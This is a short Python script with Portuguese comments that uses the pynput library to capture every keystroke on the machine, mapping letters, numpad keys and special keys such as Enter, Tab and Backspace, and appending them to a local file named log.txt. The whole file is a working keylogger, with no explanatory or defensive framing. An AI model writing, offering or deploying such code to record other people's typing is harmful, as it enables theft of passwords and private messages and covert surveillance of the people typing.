from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

NUMPAD = {
    96: "0", 97: "1", 98: "2", 99: "3", 100: "4",
    101: "5", 102: "6", 103: "7", 104: "8", 105: "9",
    106: "*", 107: "+", 109: "-", 110: ".", 111: "/"
}

def on_press(key):
    # tecla normal (letra, número, símbolo)
    if hasattr(key, "char") and key.char is not None:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
        return

    # se for tecla do teclado numérico (numpad)
    if hasattr(key, "vk") and key.vk in NUMPAD:
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(NUMPAD[key.vk])
        return

    # teclas especiais
    with open("log.txt", "a", encoding="utf-8") as f:
        if key == keyboard.Key.space:
            f.write(" ")
        elif key == keyboard.Key.enter:
            f.write("\n")
        elif key == keyboard.Key.tab:
            f.write("\t")
        elif key == keyboard.Key.backspace:
            f.write(" [BACKSPACE] ")
        elif key == keyboard.Key.esc:
            f.write(" [ESC] ")
        elif key in IGNORAR:
            pass
        else:
            f.write(f"[{key}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()